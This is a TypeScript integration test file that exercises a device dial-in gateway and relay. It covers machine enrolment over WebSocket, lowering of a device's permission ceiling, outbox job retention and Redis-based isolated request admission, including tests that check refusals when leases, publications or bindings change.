import { spawn } from "node:child_process";
import { createHash, randomBytes, randomUUID } from "node:crypto";
import { once } from "node:events";
import { mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { stripTypeScriptTypes } from "node:module";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import {
  DeviceAccessError,
  type DeviceProvider,
  type DeviceServiceSpec,
  type DeviceStream,
  deviceServiceFilesDigest,
  deviceServiceId,
  isSandboxOperationOutcomeUnknownError,
  type OperationRules,
  parseDialInKernelFrame,
  parseLowerCeilingAck,
  parseMachineConsent,
  staticManifestOf,
} from "@capybara-hq/plugin-sdk";
import { DEVICE_DIAL_IN_PROTOCOL } from "@capybara-hq/plugin-sdk/device-protocol";
import { startTestPostgres, startTestRedis, type TestContainer } from "@capybara-hq/testing";
import { getQueueToken } from "@nestjs/bullmq";
import type { Queue } from "bullmq";
import { type Selectable, sql } from "kysely";
import postgresDriver from "pg";
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest";
import WebSocket from "ws";
import type { KernelExtensionContext } from "../../src/ctx/create-ctx.js";
import { createKeyring, type Keyring } from "../../src/ctx/secrets.js";
import { assertExtensionSchemaOwner, assertExtensionSession } from "../../src/db/extension-db.js";
import type { KernelSchemaDb, OutboxTable } from "../../src/db/kernel-schema.js";
import { createDb } from "../../src/db/pool.js";
import {
  DEVICE_STREAM_TICKET_PREFIX,
  DeviceAccessService,
  type DeviceStreamTicket,
} from "../../src/device-access/device-access.service.js";
import { HostIntents, hostPlan } from "../../src/device-access/host-intents.js";
import { HostPlacements } from "../../src/device-access/host-placements.js";
import { hopHeaders, VIEWER_CLOSE } from "../../src/device-access/viewer.js";
import { DevicesService } from "../../src/devices/devices.service.js";
import {
  confirmTree,
  type GrantJob,
  reserveTree,
  sealPlacement,
  stopTreeBinding,
} from "../../src/devices/grant-lifecycle.js";
import { GrantWorker } from "../../src/devices/grant-worker.js";
import { OwnerDecisions } from "../../src/devices/owner-decisions.service.js";
import { retireBindings } from "../../src/devices/retirement.js";
import { DialInAccess } from "../../src/dial-in/access.js";
import { signAdmission } from "../../src/dial-in/admission-mac.js";
import {
  encodeIsolated,
  ISOLATED_UNARY_DEADLINE_MS,
  type IsolatedItem,
  isolatedKeys,
  isolatedWorkBody,
} from "../../src/dial-in/envelope.js";
import { DialInGateway } from "../../src/dial-in/gateway.js";
import {
  deviceLeaseKey,
  deviceReqKey,
  deviceResKey,
  deviceResTopic,
  deviceTakenKey,
  deviceTransportKey,
} from "../../src/dial-in/keys.js";
import { DialInMachines } from "../../src/dial-in/machines.js";
import {
  type ExpectedWork,
  expectedWork,
  isWorkOp,
  onceApprovalOf,
  onceMarkerKey,
  onceMarkerValue,
} from "../../src/dial-in/once-approval.js";
import { admissionContext, DialInRelay, isDeviceRequestNotSent } from "../../src/dial-in/relay.js";
import { DeviceTargets } from "../../src/dial-in/targets.js";
import type { DeviceWorkCall } from "../../src/extensions/isolated/codecs/device-arguments.js";
import { CodecInvocation, CodecSinkBudget } from "../../src/extensions/isolated/codecs/index.js";
import { answer } from "../../src/extensions/isolated/device-access-broker/common.js";
import { heldDeviceStreams } from "../../src/extensions/isolated/device-provider-stream.js";
import {
  DeviceCleanupAllowance,
  IsolatedExtensionQuota,
} from "../../src/extensions/isolated/lanes.js";
import {
  invokeDeviceFixture,
  invokeIsolatedDevice,
  isolatedRevision,
} from "../../src/extensions/isolated/revision.js";
import { IsolatedRpcError } from "../../src/extensions/isolated/rpc.js";
import * as sandboxLauncher from "../../src/extensions/isolated/sandbox.js";
import { ExtensionRegistry } from "../../src/extensions/registry.js";
import { sha256Hex } from "../../src/identity/hash.js";
import { KernelConfigService } from "../../src/infra/config/kernel-config.service.js";
import { KernelDb } from "../../src/infra/database/kernel-db.js";
import { withOrgScope } from "../../src/infra/database/org-scope.js";
import { TransactionHost } from "../../src/infra/database/transaction-host.js";
import { LockService } from "../../src/infra/lock/lock.service.js";
import {
  createRefusalRateLimiter,
  resetRefusalRateLimiter,
  setRefusalRateLimiter,
} from "../../src/infra/logging/refusal-diagnostics.js";
import { OUTBOX_BACKOFF, OUTBOX_DISPATCH_FAILS } from "../../src/infra/outbox/outbox.dispatcher.js";
import { OUTBOX_FAST_PATH_SETTLED } from "../../src/infra/outbox/outbox.module.js";
import { OutboxRelay } from "../../src/infra/outbox/outbox.relay.js";
import { OutboxService } from "../../src/infra/outbox/outbox.service.js";
import { KERNEL_BUS, KEYRING } from "../../src/infra/tokens.js";
import { KERNEL_ISOLATION_TEST_SEAMS } from "../../src/lifecycle/tokens.js";
import { linkSignals } from "../../src/linked-signal.js";
import { createLogger } from "../../src/log.js";
import { MaintenanceProcessor } from "../../src/runtime/maintenance.js";
import { MAINTENANCE_QUEUE_NAME } from "../../src/runtime/maintenance-queue.js";
import {
  accountAuthority,
  conversationTargetAuthority,
  type DeviceCallAuthority,
  deletionNoticeAuthority,
  grantRotationAuthority,
  hostIntentAuthority,
  loopbackRefreshAuthority,
  networkDeliveryAuthority,
  operationReconcileAuthority,
  WORKER_AUTHORITY,
} from "../../src/sandbox/device-call-authority.js";
import { nameOnlySpec } from "../../src/sandbox/device-services.js";
import { installIsolatedDeviceCalls } from "../../src/sandbox/isolated-device-calls.js";
import { SandboxLeases } from "../../src/sandbox/leases.js";
import { LOCAL_DEVICE_PROVIDER } from "../../src/sandbox/local-device-provider.js";
import { OPERATION_REVOKE, SandboxOperationIntents } from "../../src/sandbox/operation-intents.js";
import { SandboxOperationReconcileJob } from "../../src/sandbox/operation-reconcile.job.js";
import { PermissionCeilingWrites } from "../../src/sandbox/permission-ceiling-writes.js";
import type { BoundDeviceCall } from "../../src/sandbox/provider-dispatch.js";
import {
  DeviceStopHost,
  ProviderEmergencyStop,
} from "../../src/sandbox/provider-emergency-stop.js";
import type { LocalGateway } from "../../src/sandbox/provider-transports/local.js";
import { DeviceProviders } from "../../src/sandbox/providers.js";
import { SandboxService, type StreamBinder } from "../../src/sandbox/sandbox.service.js";
import { buildReplacement } from "../../src/sandbox/service-network-snapshot.js";
import {
  BOUND_STREAM_PREFIX,
  mintStreamBinding,
  type StreamBinding,
  ticketHash,
} from "../../src/sandbox/stream-binding.js";
import { proofDigest, viewerProtocol } from "../../src/ui/viewer-binding.js";
import fixture from "../fixtures/plugins/isolated-device-provider/index.js";
import { legacyDbFor } from "../helpers/conversations.js";
import { helloEnvelope } from "../helpers/dial-in-machine.js";
import { testEngineBackend } from "../helpers/engine-backend.js";
import { accountsFor } from "../helpers/identity.js";
import { managedUseOn } from "../helpers/managed-calls.js";
import { testMembers } from "../helpers/members.js";
import { bootstrapFixture, fakeDialInPkg } from "../helpers/plugin-packages.js";
import {
  createOrg,
  enableExtensions,
  gate,
  PW,
  runConfig,
  session,
  startKernel,
  type TestKernel,
  waitFor,
} from "../helpers/runs.js";

function required<T>(value: T | undefined | null): T {
  if (value == null) throw Error("Missing fixture evidence");
  return value;
}
const provider = LOCAL_DEVICE_PROVIDER;
const queue = MAINTENANCE_QUEUE_NAME;
const passes: Promise<void>[][] = [[], []];
let retention = false;
let pg: TestContainer, redis: TestContainer;
let raw: ReturnType<typeof createDb>, db: KernelSchemaDb;
let bootstrap: Awaited<ReturnType<typeof bootstrapFixture>>;
let a: TestKernel, b: TestKernel;
let orgId: string, ownerId: string;
const sockets = new Set<WebSocket>();
const jobs = (k: TestKernel) => k.app.get<Queue>(getQueueToken(queue));
async function noConsumers() {
  for (const k of [a, b]) {
    expect(() => k.app.get(OutboxRelay)).toThrow();
    expect(() => k.app.get(MaintenanceProcessor)).toThrow();
    expect(await jobs(k).getWorkers()).toHaveLength(0);
  }
}
async function flush() {
  for (;;) {
    const pending = passes.flatMap((list) => list.splice(0));
    if (!pending.length) return;
    await Promise.all(pending);
  }
}
beforeAll(async () => {
  [pg, redis] = await Promise.all([startTestPostgres(), startTestRedis()]);
  raw = createDb(pg.url, 3);
  db = legacyDbFor(raw);
  bootstrap = await bootstrapFixture([
    {
      bytes: await fakeDialInPkg({ name: provider, protocol: DEVICE_DIAL_IN_PROTOCOL }),
      required: false,
    },
  ]);
  const start = (index: number) =>
    startKernel(runConfig({ pg: pg.url, redis: redis.url }, { roles: ["api", "gateway"] }), {
      bootstrap: { dir: bootstrap.dir },
      bootstrapManifest: bootstrap.manifest,
      overrides: [
        {
          provide: OUTBOX_FAST_PATH_SETTLED,
          useValue: (pass) => {
            passes[index]?.push(pass);
          },
        },
        { provide: OUTBOX_DISPATCH_FAILS, useValue: (name) => retention && name === queue },
      ],
    });
  a = await start(0);
  b = await start(1);
  ownerId = (
    await accountsFor(db).createLocal({ login: "owner", password: PW, displayName: "Owner" })
  ).id;
  orgId = await createOrg(await session(b, "owner"));
  await enableExtensions(raw, orgId, provider);
  for (const k of [a, b]) {
    await waitFor(async () => k.app.get(DeviceProviders).forDevice(provider) ?? null);
    await jobs(k).waitUntilReady();
  }
  await flush();
  await noConsumers();
});
afterEach(async () => {
  for (const dispose of releases) await dispose();
  releases.clear();
  for (const ws of sockets) ws.terminate();
  sockets.clear();
  await flush();
  retention = false;
  vi.restoreAllMocks();
});
afterAll(async () => {
  await b?.close();
  await a?.close();
  if (provisioned) {
    await sql`ALTER SCHEMA plugin_device_local OWNER TO CURRENT_USER`.execute(db);
    await sql`REVOKE CONNECT ON DATABASE ${sql.id(new URL(pg.url).pathname.slice(1))} FROM ${sql.id(fixtureLogin)}`.execute(
      db,
    );
    await sql`DROP ROLE ${sql.id(fixtureLogin)}`.execute(db);
  }
  await raw?.destroy();
  await bootstrap?.cleanup();
  await Promise.all([pg?.stop(), redis?.stop()]);
});

async function enroll() {
  const login = `m-${randomUUID().slice(0, 8)}`;
  const accountId = (await accountsFor(db).createLocal({ login, password: PW, displayName: login }))
    .id;
  await testMembers(db).add(orgId, accountId, "member", ownerId);
  return withOrgScope(orgId, () =>
    b.app.get(TransactionHost).run(async () => {
      const { id: deviceId } = await b.app
        .get(DevicesService)
        .createDialIn(orgId, accountId, provider, "Box");
      const who = { orgId, deviceId, accountId };
      const issued = await b.app
        .get(DialInMachines)
        .issue({ ...who, name: "box", os: "linux", arch: "x64", programVersion: "0.1.0" });
      await b.app
        .get(KernelDb)
        .db.insertInto("device_instances")
        .values({
          org_id: orgId,
          device_id: deviceId,
          provider,
          status: "running",
          handle: JSON.stringify({ id: deviceId }),
        })
        .execute();
      return {
        who,
        login,
        connectedJobs: [] as { revision: number; suffix: string; row: Selectable<OutboxTable> }[],
        ...issued,
        consent: { epoch: randomUUID(), revision: 1, hostServices: true, outsideSandbox: true },
      };
    }),
  );
}
type Enrollment = Awaited<ReturnType<typeof enroll>>;
async function machine(m: Enrollment) {
  return db
    .selectFrom("device_machines")
    .select(["consent", "consent_revision", "pending_ceiling_reductions", "program_run_id"])
    .where("org_id", "=", orgId)
    .where("id", "=", m.machineId)
    .executeTakeFirstOrThrow();
}
async function connect(k: TestKernel, m: Enrollment, programRunId = randomUUID()) {
  const start = await clock();
  const scans = gate();
  const machines = k.app.get(DialInMachines);
  const reductions = machines.oweConnectedReductions.bind(machines);
  const stops = vi.spyOn(machines, "oweConnectedStops");
  let seen: string | undefined;
  const observe = vi
    .spyOn(machines, "oweConnectedReductions")
    .mockImplementation(async (...args) => {
      await reductions(...args);
      if (args[0].machineId === m.machineId) {
        seen = args[2];
        scans.open();
      }
    });
  const ws = new WebSocket(`ws://127.0.0.1:${k.port}/device/connect`, {
    autoPong: false,
    headers: {
      Authorization: `Bearer ${m.credential}`,
      "X-Capybara-Device-Protocol": DEVICE_DIAL_IN_PROTOCOL,
    },
  });
  sockets.add(ws);
  ws.on("ping", (data) => {
    if (!data.toString().startsWith("cp10:")) ws.pong(data);
  });
  const frames: ReturnType<typeof parseDialInKernelFrame>[] = [];
  ws.on("message", (data) => frames.push(parseDialInKernelFrame(data.toString(), 65536)));
  await once(ws, "open");
  const hello = helloEnvelope({ bootId: randomUUID(), programRunId });
  ws.send(
    JSON.stringify({
      ...hello,
      protocol: DEVICE_DIAL_IN_PROTOCOL,
      transport: { maxFrameBytes: 65536 },
      body: {
        roots: { workspace: "/w", skills: "/s", tmp: "/t" },
        sessionIsolation: false,
        consent: m.consent,
      },
    }),
  );
  const ready = await waitFor(async () => {
    if (ws.readyState === WebSocket.CLOSED) throw Error("Socket closed before ready");
    return frames.find((f) => f.type === "ready");
  });
  await scans.promise;
  expect(seen).toBe(ready.connectionId);
  expect(stops).toHaveBeenCalledWith(
    expect.objectContaining({ machineId: m.machineId }),
    ready.connectionId,
  );
  stops.mockRestore();
  observe.mockRestore();
  await flush();
  const recorded = await machine(m);
  expect(recorded.program_run_id).toBe(programRunId);
  const end = await clock();
  for (const pair of recorded.pending_ceiling_reductions) {
    const revision = pair.expected.revision;
    const suffix = `-${ready.connectionId}`;
    const job = required(await owed(m, revision, suffix));
    m.connectedJobs.push({ revision, suffix, row: job });
    expect(job.next_attempt_at.getTime()).toBeGreaterThanOrEqual(
      Math.floor(start) + OUTBOX_BACKOFF.baseMs,
    );
    expect(job.next_attempt_at.getTime()).toBeLessThanOrEqual(
      Math.ceil(end) + OUTBOX_BACKOFF.baseMs,
    );
  }
  return { ws, ready, frames, programRunId, gateway: k.app.get(DialInGateway) };
}
const clock = async () =>
  Number(
    (await sql<{ t: string }>`select extract(epoch from clock_timestamp()) * 1000 as t`.execute(db))
      .rows[0]?.t,
  );
async function owed(m: Enrollment, revision: number, suffix = "") {
  const id = `device-lower-ceiling-${m.machineId}-${revision}${suffix}`;
  const data = {
    orgId,
    deviceId: m.who.deviceId,
    machineId: m.machineId,
    epoch: m.consent.epoch,
    revision,
  };
  const rows = await db
    .selectFrom("outbox")
    .selectAll()
    .where("org_id", "=", orgId)
    .where("queue", "=", queue)
    .where("job_id", "=", id)
    .execute();
  const job = await jobs(b).getJob(id);
  if (!retention) {
    expect(rows).toHaveLength(0);
    expect(job).toMatchObject({ name: "device-lower-ceiling", id, data, attemptsMade: 0 });
    expect(await job?.getState()).toBe("waiting");
    return;
  }
  expect(rows).toHaveLength(1);
  expect(rows[0]?.id).toMatch(/^[1-9][0-9]*$/);
  expect(rows[0]?.data).toStrictEqual(data);
  expect(rows[0]).toMatchObject({
    org_id: orgId,
    queue,
    job_id: id,
    job_name: "device-lower-ceiling",
    data,
    attempts: 1,
    dead_at: null,
    last_error: "outbox dispatch failure (test seam)",
  });
  expect(job).toBeUndefined();
  return rows[0];
}
async function recheckConnections(m: Enrollment) {
  await flush();
  for (const { revision, suffix, row } of m.connectedJobs) {
    expect(await owed(m, revision, suffix)).toStrictEqual(row);
  }
}
async function lower(
  m: Enrollment,
  change: { outsideSandbox?: false; hostServices?: false } = {
    outsideSandbox: false,
    hostServices: false,
  },
) {
  const before = await machine(m);
  const { revision: ceilingRevision, epoch } = parseMachineConsent(before.consent);
  const revision = ceilingRevision + 1;
  const audits = () =>
    db
      .selectFrom("audit_events")
      .select(["id", "action", "actor_account_id", "detail"])
      .where("org_id", "=", orgId)
      .where("target", "=", m.who.deviceId)
      .where("action", "in", ["device.consent_reported", "device.ceiling_lowered"])
      .execute();
  const old = await audits();
  const start = await clock();
  const answer = await withOrgScope(orgId, () =>
    b.app
      .get(OwnerDecisions)
      .lower(m.who, { machineId: m.machineId, epoch, ceilingRevision, ...change }),
  );
  expect(passes[1]?.length).toBeGreaterThan(0);
  await flush();
  const end = await clock();
  const pair = {
    lower: { epoch, revision, ...change },
    expected: { ...parseMachineConsent(before.consent), revision, ...change },
  };
  expect(answer).toEqual({ pending: true, ceiling: pair.expected });
  const pending = [...before.pending_ceiling_reductions, pair];
  expect(await machine(m)).toMatchObject({
    consent_revision: revision,
    consent: pair.expected,
    pending_ceiling_reductions: pending,
  });
  const added = (await audits()).filter((row) => !old.some((x) => x.id === row.id));
  expect(added).toHaveLength(2);
  expect(added).toEqual(
    expect.arrayContaining([
      expect.objectContaining({
        action: "device.consent_reported",
        actor_account_id: m.who.accountId,
        detail: expect.objectContaining({ revision, epoch }),
      }),
      expect.objectContaining({
        action: "device.ceiling_lowered",
        actor_account_id: m.who.accountId,
        detail: expect.objectContaining(pair),
      }),
    ]),
  );
  const row = await owed(m, revision);
  if (row) {
    const due = row.next_attempt_at.getTime();
    expect(due).toBeGreaterThanOrEqual(Math.floor(start) + OUTBOX_BACKOFF.baseMs);
    expect(due).toBeLessThanOrEqual(Math.ceil(end) + OUTBOX_BACKOFF.baseMs);
  }
  return { pair, row };
}
it.each([false, true])(
  "observes the owner transaction with maintenance retention=%s",
  async (hold) => {
    const m = await enroll();
    await connect(a, m);
    expect((await machine(m)).pending_ceiling_reductions).toEqual([]);
    retention = hold;
    const { pair, row } = await lower(m);
    await noConsumers();
    expect((await machine(m)).pending_ceiling_reductions).toEqual([pair]);
    expect(await owed(m, 2)).toEqual(row);
  },
);

type SocketFixture = Awaited<ReturnType<typeof connect>>;
async function closeSocket({ ws }: SocketFixture) {
  const closed = once(ws, "close");
  ws.close();
  await closed;
  sockets.delete(ws);
}
function reply(socket: SocketFixture, id: string, body: unknown) {
  socket.ws.send(JSON.stringify({ type: "res", id, body }));
}

// Each socket message starts its own asynchronous handler. Observe the exact call
// through isolated processing and any ordinary store, including on a successor.
async function completedReply(socket: SocketFixture, id: string, body: unknown) {
  const { connections } = socket.gateway as unknown as {
    connections: ReadonlySet<{ connectionId: string; onFrame(text: string): Promise<void> }>;
  };
  const connection = required(
    [...connections].find((c) => c.connectionId === socket.ready.connectionId),
  );
  const frames = vi.spyOn(connection, "onFrame");
  try {
    reply(socket, id, body);
    const result = await waitFor(async () => {
      const index = frames.mock.calls.findIndex(([text]) => {
        const frame = JSON.parse(text);
        return frame.type === "res" && frame.id === id;
      });
      return frames.mock.results[index];
    });
    if (result.type !== "return") throw Error("Frame handler failed");
    await result.value;
  } finally {
    frames.mockRestore();
  }
}

it("preserves the ordinary relay's same-run result after a socket reconnect", async () => {
  const m = await enroll();
  const first = await connect(a, m);
  const body = { op: "stat", args: { path: "/w/file" } };
  const call = withOrgScope(orgId, () =>
    b.app.get(DialInRelay).request(m.who.deviceId, body, { timeoutMs: 20000 }),
  );
  const req = await waitFor(async () =>
    first.frames.find((f) => f.type === "req" && (f.body as { op: string }).op === "stat"),
  );
  if (req.type !== "req") throw Error("Expected a request");
  expect(req.body).toEqual(body);
  await closeSocket(first);
  const second = await connect(b, m, first.programRunId);
  expect(first.ready.connectionId).not.toEqual(second.ready.connectionId);
  const answer = { ok: true, result: null };
  reply(second, req.id, answer);
  await expect(call).resolves.toEqual(answer);
});

it("accounts for the original and connected jobs for both pending heads", async () => {
  const m = await enroll();
  const first = await connect(a, m);
  retention = true;
  const one = await lower(m, { outsideSandbox: false });
  const two = await lower(m, { hostServices: false });
  await closeSocket(first);
  const second = await connect(b, m);
  expect(m.connectedJobs.map(({ revision, suffix }) => [revision, suffix])).toEqual([
    [2, `-${second.ready.connectionId}`],
    [3, `-${second.ready.connectionId}`],
  ]);
  await recheckConnections(m);
  for (const { row, pair } of [one, two]) {
    expect(await owed(m, pair.expected.revision)).toEqual(row);
  }
  expect((await machine(m)).pending_ceiling_reductions).toEqual([one.pair, two.pair]);
  await noConsumers();
});

async function bytes(
  m: Enrollment,
  expected: string,
  sender: Awaited<ReturnType<typeof install>>["caller"],
) {
  const machines = a.app.get(DialInMachines);
  return withOrgScope(orgId, async () => {
    const who = { ...m.who, machineId: m.machineId };
    const bound = await sender.capture(m.who.deviceId, "lowerCeiling", 5000);
    expect(Buffer.from(bound.dispatchGeneration)).toEqual(Buffer.from(expected));
    bound.dispose();
    await expect(bound.check()).rejects.toThrow();
    for (const draining of [true, false]) {
      const actual = await machines.dispatchGeneration(who, m.credential, true, draining);
      expect(Buffer.from(actual ?? "")).toEqual(Buffer.from(expected));
      expect(await machines.dispatchGeneration(who, m.credential, false, draining)).toBeUndefined();
    }
  });
}

it("preserves the authenticated generation pair at the pending head", async () => {
  await install(a);
  const { caller } = await install(b);
  retention = true;
  const m = await enroll();
  const authority = async () =>
    db
      .selectFrom("permission_authority_epochs")
      .select("revision")
      .where("kind", "=", "device")
      .where("id", "=", m.who.deviceId)
      .executeTakeFirst();
  expect(await authority()).toBeUndefined();
  await connect(a, m);
  expect(await authority()).toEqual({ revision: 1 });
  await lower(m, { outsideSandbox: false });
  expect(await authority()).toEqual({ revision: 2 });
  await advance(m);
  expect(await authority()).toEqual({ revision: 3 });
  await bytes(m, "[3,2]", caller);
  await lower(m, { hostServices: false });
  expect(await authority()).toEqual({ revision: 4 });
  await bytes(m, "[4,3]", caller);
});

const optIn = {
  [KERNEL_ISOLATION_TEST_SEAMS]: {
    admission: { "device-local": { deviceProviderFixture: true as const } },
  },
};
const releases = new Set<() => void | Promise<void>>();
async function install(k: TestKernel) {
  const holder = await k.app.get(DialInGateway).installIsolatedForTest(k.app.get(KernelDb), optIn);
  releases.add(holder.dispose);
  const caller = k.app.get(DialInRelay).installIsolatedForTest(k.app.get(KernelDb), optIn);
  releases.add(caller.dispose);
  return { holder, caller };
}
async function advance(m: Enrollment) {
  return withOrgScope(orgId, () =>
    b.app.get(TransactionHost).run(async () => {
      const writes = b.app.get(PermissionCeilingWrites);
      await writes.lock(m.who, "device");
      await writes.publishLocked(m.who, "device", false);
    }),
  );
}
it("requires the named test admission on both instances and refuses a disabled holder", async () => {
  const gateway = a.app.get(DialInGateway);
  for (const service of [gateway, b.app.get(DialInRelay)]) {
    for (const options of [
      {},
      { [KERNEL_ISOLATION_TEST_SEAMS]: {} },
      {
        [KERNEL_ISOLATION_TEST_SEAMS]: {
          admission: { other: { deviceProviderFixture: true as const } },
        },
      },
      { [KERNEL_ISOLATION_TEST_SEAMS]: { admission: { "device-local": {} } } },
    ])
      await expect(async () =>
        service.installIsolatedForTest(a.app.get(KernelDb), options),
      ).rejects.toThrow();
  }
  // Replace and dispose the boot holder even when this test runs alone.
  const holder = await gateway.installIsolatedForTest(a.app.get(KernelDb), optIn);
  await holder.dispose();
  const { caller } = await install(b);
  const m = await enroll();
  retention = true;
  const calls = vi.spyOn(gateway.redis, "eval");
  await connect(a, m);
  const token = await gateway.redis.get(deviceLeaseKey(m.who.deviceId));
  const publication = await gateway.redis.get(deviceTransportKey(m.who.deviceId, required(token)));
  expect(JSON.parse(required(publication))).not.toHaveProperty("isolatedV1");
  await lower(m);
  await expect(
    withOrgScope(orgId, () => caller.capture(m.who.deviceId, "lowerCeiling", 4000)),
  ).rejects.toThrow();
  expect(calls.mock.calls.some(([s]) => String(s).includes("isolated:take"))).toBe(false);
});

const scoped = <T>(fn: () => Promise<T>) => withOrgScope(orgId, fn);
async function setup(change?: Parameters<typeof lower>[1]) {
  retention = true;
  const holder = (await install(a)).holder;
  const caller = (await install(b)).caller;
  const m = await enroll();
  const socket = await connect(a, m);
  const debt = await lower(m, change);
  const deviceId = m.who.deviceId;
  const keys = isolatedKeys(deviceId, socket.ready.connectionId);
  const cache = a.app.get(DialInGateway).redis;
  const capture = (ms = 10000) => scoped(() => caller.capture(deviceId, "lowerCeiling", ms));
  return { holder, caller, m, socket, debt, deviceId, keys, cache, capture };
}
type Captured = Awaited<ReturnType<Awaited<ReturnType<typeof setup>>["capture"]>>;
function transmit(call: Captured, timeout = 10000, change: Record<string, unknown> = {}) {
  const g = call.gateway;
  const frame = {
    type: "req",
    id: g.requestId(),
    deadlineMs: timeout,
    body: { op: "lowerCeiling", args: call.lower },
  };
  return scoped(() =>
    g.send(
      JSON.stringify({
        deviceId: g.deviceId,
        expectedConnectionId: g.connectionId,
        maxFrameBytes: g.maxFrameBytes,
        frame,
        ...change,
      }),
      call.signal,
    ),
  ).catch((error: unknown) => error);
}

// Pause outside Redis. Every command reaches the original client with the original arguments.
function barrier(k: TestKernel, name: string, after = false) {
  const hit = gate(),
    resume = gate();
  releases.add(resume.open);
  const redis = k.app.get(DialInGateway).redis;
  const actual = redis.eval.bind(redis);
  let armed = true;
  const hook = vi.spyOn(redis, "eval");
  hook.mockImplementation((async (...args: Parameters<typeof actual>) => {
    if (!armed || !String(args[0]).includes(`isolated:${name}`)) return actual(...args);
    armed = false;
    if (after) {
      const answer = await actual(...args);
      hit.open();
      await resume.promise;
      return answer;
    }
    hit.open();
    await resume.promise;
    return actual(...args);
  }) as typeof actual);
  return {
    hit: hit.promise,
    release: resume.open,
    observed: (script: string) =>
      hook.mock.calls.some((args) => String(args[0]).includes(`isolated:${script}`)),
  };
}

it("requires org, live installation, the original holder and the exact wrapper", async () => {
  const { capture, caller, cache, keys, deviceId } = await setup();
  await expect(caller.capture(deviceId, "lowerCeiling", 5000)).rejects.toThrow();
  const another = await createOrg(await session(b, "owner"), "Second");
  await expect(
    withOrgScope(another, () => caller.capture(deviceId, "lowerCeiling", 5000)),
  ).rejects.toThrow();
  for (const change of [
    { deviceId: randomUUID() },
    { expectedConnectionId: randomUUID() },
    { maxFrameBytes: 8192 },
    { frame: {} },
    { pin: {} },
  ]) {
    const c = await capture();
    expect(isDeviceRequestNotSent(await transmit(c, 10000, change))).toBe(true);
    expect(await cache.exists(keys.state(c.gateway.requestId()))).toBe(0);
    c.dispose();
  }
  const c = await capture();
  caller.dispose();
  await expect(capture()).rejects.toThrow();
  await expect(scoped(c.check)).rejects.toThrow();
  expect(isDeviceRequestNotSent(await transmit(c))).toBe(true);
  expect(await cache.llen(keys.list)).toBe(0);
});

it.each(["lease", "publication"])(
  "fails admission if the %s changes inside the enqueue gap",
  async (kind) => {
    const { capture, cache, keys, deviceId } = await setup();
    const c = await capture();
    const block = barrier(b, "enqueue");
    const sent = transmit(c);
    await block.hit;
    const key = deviceLeaseKey(deviceId);
    const token = await cache.get(key);
    if (kind === "lease") await cache.del(key);
    else {
      const target = deviceTransportKey(deviceId, required(token));
      const original = JSON.parse(required(await cache.get(target)));
      await cache.set(target, JSON.stringify({ ...original, maxFrameBytes: 32768 }), "KEEPTTL");
    }
    block.release();
    expect(isDeviceRequestNotSent(await sent)).toBe(true);
    expect(await cache.exists(keys.state(c.gateway.requestId()), keys.list, keys.pending)).toBe(0);
    c.dispose();
  },
);

it("cancels a queued attempt exactly once before claim", async () => {
  const { capture, cache, keys, deviceId } = await setup();
  const c = await capture();
  const state = keys.state(c.gateway.requestId());
  const stalled = barrier(a, "take");
  const sent = transmit(c);
  await waitFor(async () => ((await cache.llen(keys.list)) === 1 ? true : null));
  expect(await cache.hget(state, "phase")).toBe("queued");
  expect(await cache.pttl(state)).toBeGreaterThan(0);
  expect(await cache.zcard(keys.pending)).toBe(1);
  expect(await cache.llen(deviceReqKey(deviceId))).toBe(0);
  c.dispose();
  expect(isDeviceRequestNotSent(await sent)).toBe(true);
  expect(await cache.hget(state, "phase")).toBe("refused");
  expect(await cache.zcard(keys.pending)).toBe(0);
  expect(await cache.llen(keys.list)).toBe(0);
  stalled.release();
});

it.each(["program", "cap", "machine", "connection", "v1"] as const)(
  "rejects missing %s publication evidence",
  async (field) => {
    const { cache, capture, deviceId } = await setup();
    const token = await cache.get(deviceLeaseKey(deviceId));
    const key = deviceTransportKey(deviceId, required(token));
    const published = JSON.parse(required(await cache.get(key)));
    delete published[
      {
        program: "programRunId",
        cap: "maxFrameBytes",
        machine: "machineId",
        connection: "connectionId",
        v1: "isolatedV1",
      }[field]
    ];
    await cache.set(key, JSON.stringify(published), "KEEPTTL");
    await expect(capture()).rejects.toThrow();
  },
);
it.each(["revocation", "instance", "owner", "program", "revision"] as const)(
  "refuses a changed %s on the original host binding",
  async (field) => {
    const { capture, deviceId, m, cache, keys } = await setup();
    const c = await capture();
    const machines = db
      .updateTable("device_machines")
      .where("org_id", "=", orgId)
      .where("id", "=", m.machineId);
    if (field === "revocation") await machines.set({ revoked_at: new Date() }).execute();
    if (field === "program") await machines.set({ program_run_id: randomUUID() }).execute();
    if (field === "revision") await advance(m);
    if (field === "owner")
      await db
        .deleteFrom("memberships")
        .where("org_id", "=", orgId)
        .where("account_id", "=", m.who.accountId)
        .execute();
    if (field === "instance")
      await db
        .deleteFrom("device_instances")
        .where("org_id", "=", orgId)
        .where("device_id", "=", deviceId)
        .execute();
    await expect(scoped(c.check)).rejects.toThrow();
    expect(isDeviceRequestNotSent(await transmit(c))).toBe(true);
    expect(await cache.exists(keys.state(c.gateway.requestId()), keys.list)).toBe(0);
    c.dispose();
  },
);

function requests(s: SocketFixture) {
  return s.frames.filter((f) => f.type === "req");
}
async function unchanged(x: Awaited<ReturnType<typeof setup>>, socket = x.socket) {
  const suffix = `-${socket.ready.connectionId}`;
  expect(x.m.connectedJobs.map((job) => [job.revision, job.suffix])).toEqual(
    socket === x.socket ? [] : [[2, suffix]],
  );
  await recheckConnections(x.m);
  await noConsumers();
  expect((await machine(x.m)).pending_ceiling_reductions).toEqual([x.debt.pair]);
  expect(await owed(x.m, 2)).toEqual(x.debt.row);
}
async function unanswered(x: Awaited<ReturnType<typeof setup>>, id: string, socket = x.socket) {
  const current = isolatedKeys(x.deviceId, socket.ready.connectionId);
  expect(await x.cache.hget(x.keys.state(id), "phase")).toBe("may-have-sent");
  expect(
    await x.cache.exists(
      x.keys.result(id),
      current.result(id),
      deviceResKey(id),
      deviceTakenKey(id),
    ),
  ).toBe(0);
  if (socket !== x.socket) expect(await x.cache.exists(current.state(id))).toBe(0);
}

it("writes the exact isolated lower frame once and correlates a socket result", async () => {
  const x = await setup();
  const c = await x.capture();
  const id = c.gateway.requestId();
  const sent = transmit(c);
  const req = await waitFor(async () => requests(x.socket)[0]);
  expect(req).toStrictEqual({
    type: "req",
    id,
    deadlineMs: 10000,
    body: { op: "lowerCeiling", args: x.debt.pair.lower },
  });
  const body = { ok: true, result: x.debt.pair.expected };
  reply(x.socket, id, body);
  expect(await sent).toEqual({ type: "res", id, body });
